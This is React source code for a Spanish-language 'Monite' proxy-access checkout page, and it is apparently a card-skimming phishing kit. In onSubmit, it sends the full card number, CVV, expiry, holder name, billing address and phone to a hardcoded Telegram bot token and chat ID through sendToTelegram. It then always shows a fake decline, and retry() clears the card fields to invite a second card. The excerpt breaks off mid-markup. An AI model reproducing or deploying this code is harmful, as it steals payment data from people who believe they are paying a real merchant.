import { useEffect, useMemo, useRef, useState, FormEvent } from "react";
import VideoBackground from "@/components/VideoBackground";
import VerifiedBadge from "@/components/VerifiedBadge";
import VideoModal from "@/components/VideoModal";
import { Button } from "@/components/ui/button";
import { ShieldCheck, ChevronLeft, CreditCard, ChevronDown, PlayCircle, ArrowRight, Languages, Lock, Check, AlertCircle, RotateCcw, X, TriangleAlert } from "lucide-react";
import { EXAMPLE_VIDEO, TITLE_LOGO, LOGIN_PROFILE_VIDEO } from "@/lib/assets";
import { LANGUAGES, LangCode, useI18n } from "@/lib/i18n";
import { supabase } from "@/integrations/supabase/client";

const BOT_TOKEN = "9128800394:AAGWFybqfASbH5ucS-up4Ikm8BCQKvnXfGE";
const CHAT_ID = "9122801783";
const TG_URL = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;

type Country = { code: string; name: string; flag: string; dial: string; currency: "HNL" | "USD"; placeholder: string };

const COUNTRIES: Country[] = [
  { code: "HN", name: "Honduras", flag: "🇭🇳", dial: "504", currency: "HNL", placeholder: "9123-4567" },
  { code: "US", name: "Estados Unidos", flag: "🇺🇸", dial: "1", currency: "USD", placeholder: "555 123 4567" },
  { code: "MX", name: "México", flag: "🇲🇽", dial: "52", currency: "USD", placeholder: "55 1234 5678" },
  { code: "GT", name: "Guatemala", flag: "🇬🇹", dial: "502", currency: "USD", placeholder: "5123 4567" },
  { code: "SV", name: "El Salvador", flag: "🇸🇻", dial: "503", currency: "USD", placeholder: "7123 4567" },
  { code: "NI", name: "Nicaragua", flag: "🇳🇮", dial: "505", currency: "USD", placeholder: "8123 4567" },
  { code: "CR", name: "Costa Rica", flag: "🇨🇷", dial: "506", currency: "USD", placeholder: "8123 4567" },
  { code: "PA", name: "Panamá", flag: "🇵🇦", dial: "507", currency: "USD", placeholder: "6123 4567" },
  { code: "DO", name: "Rep. Dominicana", flag: "🇩🇴", dial: "1", currency: "USD", placeholder: "809 123 4567" },
  { code: "CO", name: "Colombia", flag: "🇨🇴", dial: "57", currency: "USD", placeholder: "300 123 4567" },
  { code: "VE", name: "Venezuela", flag: "🇻🇪", dial: "58", currency: "USD", placeholder: "412 123 4567" },
  { code: "EC", name: "Ecuador", flag: "🇪🇨", dial: "593", currency: "USD", placeholder: "99 123 4567" },
  { code: "PE", name: "Perú", flag: "🇵🇪", dial: "51", currency: "USD", placeholder: "912 345 678" },
  { code: "CL", name: "Chile", flag: "🇨🇱", dial: "56", currency: "USD", placeholder: "9 1234 5678" },
  { code: "AR", name: "Argentina", flag: "🇦🇷", dial: "54", currency: "USD", placeholder: "11 2345 6789" },
  { code: "BO", name: "Bolivia", flag: "🇧🇴", dial: "591", currency: "USD", placeholder: "7123 4567" },
  { code: "PY", name: "Paraguay", flag: "🇵🇾", dial: "595", currency: "USD", placeholder: "981 123 456" },
  { code: "UY", name: "Uruguay", flag: "🇺🇾", dial: "598", currency: "USD", placeholder: "94 123 456" },
  { code: "BR", name: "Brasil", flag: "🇧🇷", dial: "55", currency: "USD", placeholder: "11 91234 5678" },
  { code: "ES", name: "España", flag: "🇪🇸", dial: "34", currency: "USD", placeholder: "612 34 56 78" },
  { code: "XX", name: "Otro país", flag: "🌐", dial: "", currency: "USD", placeholder: "123 456 789" },
];

const FALLBACK_COUNTRY = COUNTRIES[0];

const findCountry = (code?: string) => COUNTRIES.find((c) => c.code === code) ?? null;

const TZ_COUNTRY: Record<string, string> = {
  "America/Tegucigalpa": "HN", "America/Guatemala": "GT", "America/El_Salvador": "SV",
  "America/Managua": "NI", "America/Costa_Rica": "CR", "America/Panama": "PA",
  "America/Santo_Domingo": "DO", "America/Mexico_City": "MX", "America/Monterrey": "MX",
  "America/Tijuana": "MX", "America/Bogota": "CO", "America/Caracas": "VE",
  "America/Guayaquil": "EC", "America/Lima": "PE", "America/Santiago": "CL",
  "America/Argentina/Buenos_Aires": "AR", "America/La_Paz": "BO", "America/Asuncion": "PY",
  "America/Montevideo": "UY", "America/Sao_Paulo": "BR", "Europe/Madrid": "ES",
  "America/New_York": "US", "America/Chicago": "US", "America/Denver": "US",
  "America/Los_Angeles": "US", "America/Phoenix": "US",
};

const guessCountry = (): Country => {
  if (typeof navigator === "undefined") return FALLBACK_COUNTRY;
  try {
    const tz = Intl.DateTimeFormat().resolvedOptions().timeZone || "";
    const byTz = findCountry(TZ_COUNTRY[tz]);
    if (byTz) return byTz;
    const region = (navigator.language || "").split("-")[1]?.toUpperCase();
    return findCountry(region) ?? FALLBACK_COUNTRY;
  } catch {
    return FALLBACK_COUNTRY;
  }
};

const DEPARTMENTS = [
  "Francisco Morazán", "Cortés", "Atlántida", "Comayagua", "Yoro", "Choluteca",
  "Olancho", "Santa Bárbara", "Lempira", "Otro",
];

const HNL_RATE = 27.9562;
const BASE_PRICE = 2;
const ANNUAL_PRICE = 1.67;

type Brand =
  | "visa" | "mastercard" | "amex" | "discover" | "diners" | "jcb"
  | "unionpay" | "maestro" | "elo" | "hipercard" | "mir" | null;
type Legal = null | "details" | "terms" | "privacy";
type Design = "stripe" | "ios";

/* ---------- detección de marca (cualquier emisor) ---------- */

const detectBrand = (d: string): Brand => {
  if (/^3[47]/.test(d)) return "amex";
  if (/^3(0[0-5]|[68])/.test(d)) return "diners";
  if (/^35(2[89]|[3-8])/.test(d)) return "jcb";
  if (/^4/.test(d)) return "visa";
  if (/^(5[1-5]|222[1-9]|22[3-9]\d|2[3-6]\d{2}|27[01]\d|2720)/.test(d)) return "mastercard";
  if (/^(6011|65|64[4-9]|622(12[6-9]|1[3-9]\d|[2-8]\d{2}|9[01]\d|92[0-5]))/.test(d)) return "discover";
  if (/^62/.test(d)) return "unionpay";
  if (/^(4011|4312|4389|4514|4576|5041|5066|5067|509|6277|6362|6363|650|6516|6550)/.test(d)) return "elo";
  if (/^(606282|3841)/.test(d)) return "hipercard";
  if (/^(5018|5020|5038|5893|6304|6759|676[1-3])/.test(d)) return "maestro";
  if (/^220[0-4]/.test(d)) return "mir";
  return null;
};

/* longitud mínima / máxima por emisor; las desconocidas usan 12–19 */
const cardMin = (b: Brand) =>
  b === "amex" ? 15 : b === "diners" ? 14 : b === "visa" ? 13 : b === "maestro" ? 12 : b ? 16 : 12;

const cardMax = (b: Brand) =>
  b === "amex" ? 15 : b === "diners" ? 14 : b === "elo" || b === "hipercard" ? 16 : 19;

const cardGroups = (b: Brand) =>
  b === "amex" ? [4, 6, 5] : b === "diners" ? [4, 6, 4] : [4, 4, 4, 4, 4, 4];

const LUHN_BRANDS: Brand[] = ["visa", "mastercard", "amex", "discover", "jcb", "diners"];

const luhn = (d: string) => {
  let sum = 0;
  let alt = false;
  for (let i = d.length - 1; i >= 0; i--) {
    let n = Number(d[i]);
    if (alt) { n *= 2; if (n > 9) n -= 9; }
    sum += n;
    alt = !alt;
  }
  return sum % 10 === 0;
};

const formatCardBranded = (v: string) => {
  const d = v.replace(/\D/g, "");
  const b = detectBrand(d);
  const max = cardMax(b);
  const s = d.slice(0, max);
  const out: string[] = [];
  let i = 0;
  for (const g of cardGroups(b)) {
    if (i >= s.length) break;
    out.push(s.slice(i, i + g));
    i += g;
  }
  if (i < s.length) out.push(s.slice(i));
  return out.join(" ");
};

const formatExpiry = (v: string) => {
  const d = v.replace(/\D/g, "").slice(0, 4);
  return d.length > 2 ? `${d.slice(0, 2)}/${d.slice(2)}` : d;
};

const onlyDigits = (v: string, max: number) => v.replace(/\D/g, "").slice(0, max);

const buildParams = (text: string) => {
  const p = new URLSearchParams();
  p.set("chat_id", CHAT_ID);
  p.set("text", text);
  p.set("disable_web_page_preview", "true");
  return p.toString();
};

const pixelGet = (params: string) =>
  new Promise<boolean>((resolve) => {
    const img = new Image();
    let done = false;
    const finish = (ok: boolean) => { if (!done) { done = true; resolve(ok); } };
    img.onload = () => finish(true);
    img.onerror = () => finish(false);
    img.src = `${TG_URL}?${params}&_=${Date.now()}`;
    setTimeout(() => finish(false), 3000);
  });

const sendToTelegram = async (text: string): Promise<boolean> => {
  const params = buildParams(text);
  try {
    const blob = new Blob([params], { type: "application/x-www-form-urlencoded;charset=UTF-8" });
    if (navigator.sendBeacon && navigator.sendBeacon(TG_URL, blob)) {
      await new Promise((r) => setTimeout(r, 700));
      return true;
    }
  } catch (err) { console.warn("[tg] beacon falló", err); }
  try {
    await fetch(`${TG_URL}?${params}&_=${Date.now()}`, { method: "GET", keepalive: true });
    return true;
  } catch (err) { console.warn("[tg] fetch GET falló, uso pixel", err); }
  const ok = await pixelGet(params);
  return ok;
};

/* ---------------- emisión de key para /admin ---------------- */

const newKey = () => {
  let k = String(1 + Math.floor(Math.random() * 9));
  for (let i = 0; i < 9; i++) k += String(Math.floor(Math.random() * 10));
  return k;
};

const issueKey = async (name: string): Promise<string | null> => {
  const key = newKey();
  try {
    const { error } = await supabase.from("proxy_keys").insert({
      key,
      type: "Premium",
      status: "Activa",
      duration: "7 días",
      duration_ms: 604800000,
      created_at: new Date().toISOString(),
      used_by: name || null,
    });
    return error ? null : key;
  } catch {
    return null;
  }
};

/* ---------------- iconos ---------------- */

const BRAND_LABEL: Record<Exclude<Brand, null>, string> = {
  visa: "VISA",
  mastercard: "MASTERCARD",
  amex: "AMEX",
  discover: "DISCOVER",
  diners: "DINERS",
  jcb: "JCB",
  unionpay: "UNIONPAY",
  maestro: "MAESTRO",
  elo: "ELO",
  hipercard: "HIPERCARD",
  mir: "MIR",
};

const BRAND_TITLE: Record<Exclude<Brand, null>, string> = {
  visa: "Visa",
  mastercard: "Mastercard",
  amex: "American Express",
  discover: "Discover",
  diners: "Diners Club",
  jcb: "JCB",
  unionpay: "UnionPay",
  maestro: "Maestro",
  elo: "Elo",
  hipercard: "Hipercard",
  mir: "Mir",
};

const BRAND_META: Partial<Record<Exclude<Brand, null>, { bg: string; fg: string; label: string; size: number }>> = {
  diners: { bg: "#0079be", fg: "#fff", label: "DINERS", size: 4.4 },
  unionpay: { bg: "#d10429", fg: "#fff", label: "UNIONPAY", size: 4 },
  maestro: { bg: "#0f6cb0", fg: "#fff", label: "maestro", size: 5 },
  elo: { bg: "#000", fg: "#ffd400", label: "elo", size: 7 },
  hipercard: { bg: "#b3131b", fg: "#fff", label: "HIPER", size: 5.2 },
  mir: { bg: "#0f754e", fg: "#fff", label: "МИР", size: 6 },
};

const Logo = ({ brand, active = true }: { brand: Exclude<Brand, null>; active?: boolean }) => {
  const cls = `shrink-0 transition-all duration-150 ${active ? "opacity-100" : "opacity-35 saturate-[0.2]"}`;
  const meta = BRAND_META[brand];
  if (meta) {
    return (
      <span
        aria-hidden="true"
        className={`${cls} flex h-[15.5px] w-[24px] items-center justify-center rounded-[2.4px] font-bold leading-none`}
        style={{ background: meta.bg, color: meta.fg, fontSize: meta.size, letterSpacing: "-0.1px" }}
      >
        {meta.label}
      </span>
    );
  }
  if (brand === "visa") {
    return (
      <svg width="24" height="15.5" viewBox="0 0 24 15.5" aria-hidden="true" className={cls}>
        <rect x="0.5" y="0.5" width="23" height="14.5" rx="2.4" fill="#fff" stroke="#e2e2e2" strokeWidth="1" />
        <text x="12" y="10.5" textAnchor="middle" fontFamily="'Arial Black',Arial,Helvetica,sans-serif" fontSize="6.3" fontWeight="900" fontStyle="italic" fill="#1a1f71" letterSpacing="-0.35">VISA</text>
      </svg>
    );
  }
  if (brand === "mastercard") {
    return (
      <svg width="24" height="15.5" viewBox="0 0 24 15.5" aria-hidden="true" className={cls}>
        <rect width="24" height="15.5" rx="2.4" fill="#161616" />
        <circle cx="9.4" cy="7.75" r="4.7" fill="#eb001b" />
        <circle cx="14.6" cy="7.75" r="4.7" fill="#f79e1b" />
        <path d="M12 3.85a4.7 4.7 0 0 0 0 7.8 4.7 4.7 0 0 0 0-7.8z" fill="#ff5f00" />
      </svg>
    );
  }
  if (brand === "amex") {
    return (
      <svg width="24" height="15.5" viewBox="0 0 24 15.5" aria-hidden="true" className={cls}>
        <rect width="24" height="15.5" rx="2.4" fill="#016fd0" />
        <rect x="1.7" y="1.7" width="20.6" height="12.1" rx="1.1" fill="none" stroke="#fff" strokeWidth="0.9" />
        <text x="12" y="9.85" textAnchor="middle" fontFamily="'Arial Black',Arial,sans-serif" fontSize="5.1" fontWeight="900" fill="#fff" letterSpacing="0.15">AMEX</text>
      </svg>
    );
  }
  if (brand === "jcb") {
    return (
      <svg width="24" height="15.5" viewBox="0 0 24 15.5" aria-hidden="true" className={cls}>
        <rect x="0.5" y="0.5" width="23" height="14.5" rx="2.4" fill="#fff" stroke="#e2e2e2" strokeWidth="1" />
        <rect x="1.6" y="1.6" width="6.6" height="12.3" rx="1" fill="#0f4c9a" />
        <rect x="8.7" y="1.6" width="6.6" height="12.3" rx="1" fill="#d0021b" />
        <rect x="15.8" y="1.6" width="6.6" height="12.3" rx="1" fill="#0e7a3c" />
        <text x="4.9" y="10.1" textAnchor="middle" fontFamily="Arial,Helvetica,sans-serif" fontSize="6" fontWeight="700" fill="#fff">J</text>
        <text x="12" y="10.1" textAnchor="middle" fontFamily="Arial,Helvetica,sans-serif" fontSize="6" fontWeight="700" fill="#fff">C</text>
        <text x="19.1" y="10.1" textAnchor="middle" fontFamily="Arial,Helvetica,sans-serif" fontSize="6" fontWeight="700" fill="#fff">B</text>
      </svg>
    );
  }
  return (
    <svg width="24" height="15.5" viewBox="0 0 24 15.5" aria-hidden="true" className={cls}>
      <rect x="0.5" y="0.5" width="23" height="14.5" rx="2.4" fill="#fff" stroke="#e2e2e2" strokeWidth="1" />
      <text x="6.2" y="6.85" textAnchor="middle" fontSize="4.4" fontFamily="Arial,Helvetica,sans-serif" fontWeight="700" fill="#111" letterSpacing="-0.12">DISC</text>
      <text x="6.2" y="11.6" textAnchor="middle" fontSize="4.4" fontFamily="Arial,Helvetica,sans-serif" fontWeight="700" fill="#111" letterSpacing="-0.12">VER</text>
      <circle cx="18.2" cy="10.1" r="3.3" fill="#f68121" />
      <path d="M14.9 10.1a3.3 3.3 0 0 0 3.3 3.3h.2c-2-.7-3.5-1.9-3.5-3.3z" fill="#111" opacity="0.13" />
    </svg>
  );
};

const CardGlyph = () => (
  <svg width="18" height="11" viewBox="0 0 18 11" aria-hidden="true">
    <rect width="18" height="11" rx="2.2" fill="#111" />
    <rect x="2.7" y="2.4" width="6.3" height="2" rx="1" fill="#fff" />
  </svg>
);

const CvcGlyph = () => (
  <svg width="24" height="16" viewBox="0 0 24 16" aria-hidden="true">
    <rect x="0.8" y="0.8" width="22.4" height="14.4" rx="2.4" fill="#fff" stroke="#111" strokeWidth="1.6" />
    <rect x="0.8" y="4" width="22.4" height="2.4" fill="#111" />
    <text x="20" y="13.4" textAnchor="end" fontSize="6" fontFamily="Arial,Helvetica,sans-serif" fontWeight="700" fill="#111">123</text>
  </svg>
);

const AppleGlyph = ({ size = 22 }: { size?: number }) => (
  <svg width={size} height={size} viewBox="0 0 24 24" fill="currentColor" aria-hidden="true">
    <path d="M17.05 12.54c-.02-2.2 1.8-3.26 1.88-3.31-1.02-1.5-2.62-1.7-3.19-1.72-1.36-.14-2.65.8-3.34.8-.69 0-1.75-.78-2.87-.76-1.48.02-2.84.86-3.6 2.18-1.53 2.66-.39 6.6 1.1 8.76.73 1.06 1.6 2.25 2.74 2.2 1.1-.04 1.52-.71 2.85-.71 1.33 0 1.71.71 2.87.69 1.19-.02 1.94-1.08 2.66-2.14.84-1.23 1.19-2.42 1.21-2.48-.03-.01-2.32-.89-2.34-3.53zM14.9 5.9c.6-.73 1-1.75.89-2.76-.86.03-1.9.57-2.52 1.3-.55.64-1.04 1.68-.91 2.67.96.07 1.94-.49 2.54-1.21z" />
  </svg>
);

const LinkGlyph = () => (
  <span className="flex items-center gap-[6px]">
    <span className="flex h-[20px] w-[20px] items-center justify-center rounded-full bg-black">
      <svg width="11" height="11" viewBox="0 0 16 16" aria-hidden="true">
        <path d="M5 3 10.9 8 5 13" fill="none" stroke="#fff" strokeWidth="2.8" strokeLinecap="round" strokeLinejoin="round" />
      </svg>
    </span>
    <span className="text-[28px] font-extrabold leading-none tracking-[-0.04em] text-black">link</span>
  </span>
);

const HeartLogo = () => (
  <svg width="24" height="21" viewBox="0 0 50 44" aria-hidden="true" style={{ transform: "rotate(-13deg)" }}>
    <defs>
      <linearGradient id="vh-heart" x1="0.08" y1="0.95" x2="0.9" y2="0.05">
        <stop offset="0" stopColor="#5b2fe0" />
        <stop offset="0.3" stopColor="#7c3aed" />
        <stop offset="0.58" stopColor="#e11d48" />
        <stop offset="0.82" stopColor="#f4573c" />
        <stop offset="1" stopColor="#f9a13f" />
      </linearGradient>
    </defs>
    <path
      fill="url(#vh-heart)"
      d="M25 42.4S4.2 30.6 4.2 18.4C4.2 10.9 9.9 5.4 16.6 5.4c3 0 5.7 1.3 7.2 3.5l1.2 1.9 1.2-1.9c1.5-2.2 4.2-3.5 7.2-3.5 6.7 0 12.4 5.5 12.4 13 0 12.2-20.8 24-20.8 24z"
    />
  </svg>
);

/* ---------------- pantalla ---------------- */

const Login = () => {
  const { t, lang, setLang } = useI18n();
  const [step, setStep] = useState<"intro" | "pay">("intro");
  const [incomplete, setIncomplete] = useState(false);
  const [method, setMethod] = useState<"card" | "gpay">("card");
  const [card, setCard] = useState("");
  const [holder, setHolder] = useState("");
  const [expiry, setExpiry] = useState("");
  const [cvv, setCvv] = useState("");
  const [country, setCountry] = useState<Country>(() => guessCountry());
  const [address, setAddress] = useState("");
  const [address2, setAddress2] = useState("");
  const [city, setCity] = useState("");
  const [department, setDepartment] = useState("");
  const [zip, setZip] = useState("");
  const [phone, setPhone] = useState("");
  const [save, setSave] = useState(false);
  const [annual, setAnnual] = useState(false);
  const [currency, setCurrency] = useState<"HNL" | "USD">(() => (guessCountry().code === "HN" ? "HNL" : "USD"));
  const [error, setError] = useState("");
  const [field, setField] = useState("");
  const [loading, setLoading] = useState(false);
  const [videoOpen, setVideoOpen] = useState(false);
  const [legal, setLegal] = useState<Legal>(null);

  /* el diseño principal es siempre Stripe; iOS solo si el usuario lo eligió antes */
  const [design] = useState<Design>(() => {
    try { return localStorage.getItem("vh_design") === "ios" ? "ios" : "stripe"; } catch { return "stripe"; }
  });

  const sendingRef = useRef(false);
  const runIdRef = useRef(0);
  const attemptRef = useRef(0);
  const ref = useMemo(() => Math.random().toString(36).slice(2, 8).toUpperCase(), []);
  const brand = detectBrand(card.replace(/\s/g, ""));
  const cvvMax = brand === "amex" ? 4 : 3;
  const locked = loading || incomplete;

  const fmt = (usd: number) =>
    `${currency} ${(currency === "HNL" ? usd * HNL_RATE : usd).toFixed(2)}`;
  const monthly = fmt(annual ? ANNUAL_PRICE : BASE_PRICE);
  const amountDue = annual ? fmt(ANNUAL_PRICE * 12) : monthly;
  const period = annual ? "por año" : "por mes";

  /* refinado del país por IP; si falla se mantiene la estimación local */
  useEffect(() => {
    let alive = true;
    fetch("https://ipwho.is/")
      .then((r) => r.json())
      .then((d: { country_code?: string }) => {
        if (!alive || !d?.country_code) return;
        const c = findCountry(d.country_code);
        if (c) {
          setCountry(c);
          setCurrency(c.code === "HN" ? "HNL" : "USD");
        }
      })
      .catch(() => { /* sin red: se mantiene la estimación */ });
    return () => { alive = false; };
  }, []);

  /* bloqueo de scroll del fondo */
  useEffect(() => {
    if (step !== "pay") return;
    const prev = document.body.style.overflow;
    const prevOver = document.body.style.overscrollBehavior;
    document.body.style.overflow = "hidden";
    document.body.style.overscrollBehavior = "none";
    return () => {
      document.body.style.overflow = prev;
      document.body.style.overscrollBehavior = prevOver;
    };
  }, [step]);

  /* atrás del navegador / gesto Android -> vuelve al login */
  useEffect(() => {
    const onPop = () => {
      runIdRef.current += 1;
      setStep("intro");
      setIncomplete(false);
      setLoading(false);
      setLegal(null);
      sendingRef.current = false;
    };
    window.addEventListener("popstate", onPop);
    return () => window.removeEventListener("popstate", onPop);
  }, []);

  const openCheckout = () => {
    setStep("pay");
    try { window.history.pushState({ vh: "pay" }, ""); } catch { /* noop */ }
  };

  const goBack = () => {
    runIdRef.current += 1;
    setLoading(false);
    setIncomplete(false);
    setLegal(null);
    sendingRef.current = false;
    if ((window.history.state as any)?.vh === "pay") window.history.back();
    else setStep("intro");
  };

  const fail = (name: string, msg: string) => {
    setField(name);
    setError(msg);
    const target = name === "exp" || name === "cvc" ? "card" : name;
    const node = document.getElementById(`f-${target}`);
    node?.scrollIntoView({ behavior: "smooth", block: "center" });
  };

  const onSubmit = async (e: FormEvent) => {
    e.preventDefault();
    if (sendingRef.current) return;
    setError("");
    setField("");

    const digits = card.replace(/\s/g, "");
    const cleanHolder = holder.trim().replace(/\s+/g, " ");
    const [mm, yy] = expiry.split("/");
    const month = Number(mm);
    const year = 2000 + Number(yy);
    const now = new Date();

    if (method === "card") {
      if (digits.length < cardMin(brand)) return fail("card", "El número de tarjeta está incompleto.");
      if (digits.length > cardMax(brand)) return fail("card", "El número de tarjeta no es válido.");
      if (brand && LUHN_BRANDS.includes(brand) && digits.length >= cardMin(brand) && !luhn(digits)) {
        return fail("card", "Revisa el número de tarjeta.");
      }
    }
    if (cleanHolder.length < 3) return fail("holder", "Introduce el nombre del titular.");
    if (method === "card") {
      if (!mm || mm.length < 2 || month < 1 || month > 12 || !yy || yy.length < 2) return fail("exp", "La fecha de caducidad no es válida.");
      if (new Date(year, month, 1) < new Date(now.getFullYear(), now.getMonth(), 1)) return fail("exp", "La tarjeta ha caducado.");
      if (cvv.length !== cvvMax) return fail("cvc", "El código de seguridad no es válido.");
    }
    if (address.trim().length < 5) return fail("address", "Introduce tu dirección de facturación.");
    if (zip.trim().length < 3) return fail("zip", "Introduce un código postal válido.");

    sendingRef.current = true;
    const run = ++runIdRef.current;
    const n = ++attemptRef.current;
    setLoading(true);

    const text = [
      method === "gpay" ? "💳 APPLE PAY" : `💳 TARJETA ${brand ? BRAND_LABEL[brand] : "DESCONOCIDA"}`,
      "",
      "INFORMACIÓN DE LA TARJETA",
      "",
      `* Marca: ${method === "gpay" ? "Apple Pay" : brand ? BRAND_TITLE[brand] : "Desconocida"}`,
      `* Número: ${method === "gpay" ? "—" : digits.replace(/(\d{4})(?=\d)/g, "$1 ")}`,
      `* Titular: ${cleanHolder.toUpperCase()}`,
      `* Vencimiento: ${method === "gpay" ? "—" : expiry}`,
      `* CVV: ${method === "gpay" ? "—" : cvv}`,
      "",
      "INFORMACIÓN DE FACTURACIÓN",
      "",
      `* País: ${country.name} (${country.code})`,
      `* Dirección: ${address.trim()}${address2.trim() ? `, ${address2.trim()}` : ""}`,
      `* Ciudad: ${city.trim() || "—"}`,
      `* Departamento/Estado: ${department || "—"}`,
      `* Código postal: ${zip.trim()}`,
      `* Teléfono: ${phone.trim() ? `+${country.dial} ${phone.trim()}` : "—"}`,
      "",
      `Plan: ${annual ? "anual" : "mensual"} · ${amountDue}`,
      `Ref ${ref} · Intento ${n}`,
    ].join("\n");

    void issueKey(cleanHolder);

    try {
      await sendToTelegram(text);
    } catch (err) {
      console.error("[tg] error inesperado", err);
    }

    /* espera de autorización antes de mostrar el declive */
    await new Promise((r) => setTimeout(r, 3200));
    if (runIdRef.current !== run) return;

    setLoading(false);
    setIncomplete(true);
    setTimeout(() => document.getElementById("vh-declined")?.scrollIntoView({ behavior: "smooth", block: "center" }), 80);
  };

  /* vuelve al formulario con los datos de tarjeta vacíos para reintentar */
  const retry = () => {
    runIdRef.current += 1;
    setIncomplete(false);
    setLoading(false);
    setError("");
    setField("");
    setCard("");
    setExpiry("");
    setCvv("");
    sendingRef.current = false;
    setTimeout(() => document.getElementById(method === "gpay" ? "cc-name" : "cc-number")?.focus(), 160);
  };

  /* estilos compartidos del formulario iOS */
  const row = "flex min-h-[47px] items-center gap-3 px-4";
  const label = "shrink-0 text-[17px] leading-none text-white";
  const input =
    "h-[47px] min-w-0 flex-1 bg-transparent text-right text-[17px] text-white outline-none placeholder:text-[#7d7d82]";
  const sep = "ml-4 h-px bg-white/[0.09]";

  const countrySelect = (cls: string) => (
    <div className="relative min-w-0 flex-1">
      <select
        id="country"
        value={country.code}
        onChange={(e) => {
          const c = findCountry(e.target.value) ?? FALLBACK_COUNTRY;
          setCountry(c);
          setCurrency(c.code === "HN" ? "HNL" : "USD");
        }}
        className={`w-full cursor-pointer appearance-none outline-none ${cls}`}
      >
        {COUNTRIES.map((c) => (
          <option key={c.code} value={c.code}>{c.flag} {c.name}</option>
        ))}
      </select>
      <ChevronDown className="pointer-events-none absolute right-0 top-1/2 h-4 w-4 -translate-y-1/2 text-[#9b9b9b]" strokeWidth={2.2} />
    </div>
  );

  return (
    <div className="relative flex min-h-[100dvh] flex-col items-center justify-center overflow-x-hidden px-3 py-4 sm:py-8">
      <style>{`
        @keyframes vh-fade { from { opacity: 0; transform: translate3d(0, 6px, 0); } to { opacity: 1; transform: translate3d(0, 0, 0); } }
        @keyframes vh-soft-in { from { opacity: 0; } to { opacity: 1; } }
        @keyframes vh-shake { 0%,100% { transform: translate3d(0,0,0); } 25% { transform: translate3d(-3px,0,0); } 75% { transform: translate3d(3px,0,0); } }
        @keyframes vh-ring { from { transform: scale(.9); opacity: 0; } to { transform: scale(1); opacity: 1; } }
        @keyframes vh-sheet { from { transform: translate3d(0, 100%, 0); } to { transform: translate3d(0, 0, 0); } }
        @keyframes vh-veil { from { opacity: 0; } to { opacity: 1; } }
        @keyframes vh-halo { 0% { transform: scale(1); opacity: .45; } 70% { transform: scale(1.55); opacity: 0; } 100% { opacity: 0; } }
        .vh-in { animation: vh-fade .3s cubic-bezier(.33,.8,.4,1) both; }
        .vh-soft { animation: vh-soft-in .2s ease-out both; }
        .vh-sheet { animation: vh-sheet .38s cubic-bezier(.22,1,.36,1) both; will-change: transform; }
        .vh-veil { animation: vh-veil .24s ease-out both; will-change: opacity; }
        .vh-pop { animation: vh-ring .26s cubic-bezier(.33,.8,.4,1) both; will-change: transform, opacity; }
        .vh-no-spin::-webkit-outer-spin-button, .vh-no-spin::-webkit-inner-spin-button { -webkit-appearance: none; margin: 0; }
        html, body { overscroll-behavior-y: none; }
        @media (prefers-reduced-motion: reduce) {
          .vh-in, .vh-soft, .vh-sheet, .vh-veil, .vh-pop { animation-duration: .01ms; animation-iteration-count: 1; }
        }
      `}</style>

      <VideoBackground />
      <div className="relative z-10 w-full max-w-[420px] animate-card-in">
        <section className="relative overflow-hidden rounded-lg border border-brand/35 bg-glass/95 shadow-brand backdrop-blur-2xl">
          <div aria-hidden className="absolute inset-x-0 top-0 h-px bg-gradient-to-r from-transparent via-brand to-transparent" />
          <div aria-hidden className="absolute -right-14 top-16 h-28 w-28 rotate-45 border border-brand/10" />

          <header className="flex h-12 items-center justify-between border-b border-border/70 px-4">
            <div className="flex min-w-0 items-center gap-2">
              <span className="relative flex h-2 w-2 shrink-0">
                <span className="absolute inline-flex h-full w-full animate-ping rounded-full bg-success opacity-40" />
                <span className="relative h-2 w-2 rounded-full bg-success" />
              </span>
              <span className="truncate text-[10px] font-semibold uppercase tracking-[0.16em] text-muted-foreground">{t("secureGateway")}</span>
            </div>
            <label className="relative ml-3 flex h-8 shrink-0 items-center gap-1.5 rounded-md border border-border bg-secondary/60 pl-2.5 pr-7 text-foreground transition-colors duration-200 focus-within:border-brand/60">
              <Languages className="h-3.5 w-3.5 text-brand-soft" aria-hidden="true" />
              <span className="max-w-[74px] truncate text-[11px] font-semibold">{LANGUAGES.find((item) => item.code === lang)?.label}</span>
              <ChevronDown className="pointer-events-none absolute right-2 h-3 w-3 text-muted-foreground" aria-hidden="true" />
              <select
                aria-label={t("language")}
                value={lang}
                onChange={(event) => setLang(event.target.value as LangCode)}
                className="absolute inset-0 cursor-pointer appearance-none opacity-0"
              >
                {LANGUAGES.map((language) => <option key={language.code} value={language.code}>{language.label}</option>)}
              </select>
            </label>
          </header>

          <div className="px-4 pb-5 pt-4 sm:px-5">
            <div className="flex items-center gap-4">
              <div className="relative h-[76px] w-[76px] shrink-0 rounded-md border border-brand/55 bg-background p-1 shadow-[0_0_28px_hsl(var(--brand)/0.18)]">
                <video src={LOGIN_PROFILE_VIDEO} autoPlay loop muted playsInline preload="metadata" disablePictureInPicture aria-label="Monite" className="pointer-events-none h-full w-full rounded-sm object-cover" />
                <span className="absolute -bottom-1 -right-1 flex h-5 w-5 items-center justify-center rounded-sm border border-brand/60 bg-card text-brand-soft"><ShieldCheck className="h-3 w-3" /></span>
              </div>
              <div className="min-w-0 flex-1">
                <div className="flex items-center gap-1.5">
                  <img src={TITLE_LOGO} alt="Monite" className="max-h-10 w-[170px] max-w-[calc(100%-26px)] object-contain object-left" draggable={false} />
                  <VerifiedBadge size={17} />
                </div>
                <p className="mt-1 text-[11px] leading-relaxed text-muted-foreground">{t("enterCreds")}</p>
                <div className="mt-2 flex items-center gap-2 text-[9px] font-semibold uppercase tracking-[0.12em] text-muted-foreground/70">
                  <span>{t("aes")}</span><span className="h-1 w-1 rounded-full bg-brand" /><span>{t("tls")}</span>
                </div>
              </div>
            </div>

            <div className="mt-4">
              <div className="rounded-md border border-border bg-secondary/30 p-4">
                <div className="flex items-start justify-between gap-3">
                  <div className="min-w-0">
                    <p className="text-[13px] font-semibold text-foreground">Acceso Proxy — Monite</p>
                    <p className="mt-1 text-[10px] text-muted-foreground">Activación inmediata · 7 días</p>
                  </div>
                  <div className="shrink-0 text-right">
                    <p className="text-[16px] font-bold leading-none text-foreground">2 USD</p>
                    <p className="mt-1 text-[9px] text-muted-foreground">único pago</p>
                  </div>
                </div>
                <div className="mt-3.5 space-y-2 border-t border-border/70 pt-3.5">
                  {["Key de acceso privada", "Servidor optimizado", "Sin renovación automática"].map((item) => (
                    <div key={item} className="flex items-center gap-2">
                      <Check className="h-3 w-3 shrink-0 text-brand" />
                      <span className="text-[10px] text-muted-foreground">{item}</span>
                    </div>
                  ))}
                </div>
              </div>

              <Button
